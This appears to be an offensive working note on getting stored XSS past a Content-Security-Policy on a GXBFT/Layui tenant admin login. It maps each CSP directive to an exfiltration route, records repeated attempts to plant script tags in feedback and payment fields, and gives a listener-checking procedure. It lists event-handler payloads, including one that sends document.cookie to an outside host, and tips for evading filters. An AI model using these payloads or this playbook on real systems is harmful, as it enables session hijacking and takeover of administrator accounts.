# CSP → payload decision (case: GXBFT/Layui admin)

Observed header on a tenant admin login (`/admin/index/login`):

```
content-security-policy: default-src 'self'; script-src 'self' 'unsafe-inline' 'unsafe-eval' https://cdn.jsdelivr.net; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob: https:; font-src 'self' data:; connect-src 'self'; frame-ancestors 'self'; object-src 'none'; base-uri 'self'
```

| Directive | Consequence |
|---|---|
| `script-src 'self'` only | external `<script src=//evil>` blocked |
| `... 'unsafe-inline'` and no nonce | inline `<script>` executes |
| `... https://cdn.jsdelivr.net` | jsdelivr-hosted JS is an allowed loader if inline is filtered |
| `connect-src 'self'` | fetch/XHR to attacker host blocked |
| `img-src https:` | `<img src=https://attacker/...>` works = exfil channel |
| `frame-ancestors 'self'` | no clickjacking from another origin |
| `form-action` absent | external form POST allowed (fallback exfil) |

Case evidence: ~18 rounds planted `<script src=https://listener/s>` into feedback / survey /
payment-account fields. All stored successfully (API echoed them back verbatim), 0 callbacks.
Root cause twofold: CSP blocked external scripts, and the listener process had died. Both produce
identical "no callbacks" evidence, which is why the false conclusion survived so long.

Lesson order of operations: (a) capture CSP, (b) `curl` listener `/s` from outside, (c) pick
payload shape from the table, (d) re-check listener after planting, (e) only then interpret
silence.

innerHTML sinks never execute `<script>` even with `unsafe-inline`. Prefer:

```html
<img src=x onerror=...>
<details open ontoggle=...>
<svg><animate onbegin=... attributeName=x dur=1s>
<iframe srcdoc="&lt;script&gt;new Image().src='//h/b?c='+document.cookie&lt;/script&gt;">
```

When `onerror`/`onload` are filtered, fan out over event names and case variants before concluding
"XSS not possible".
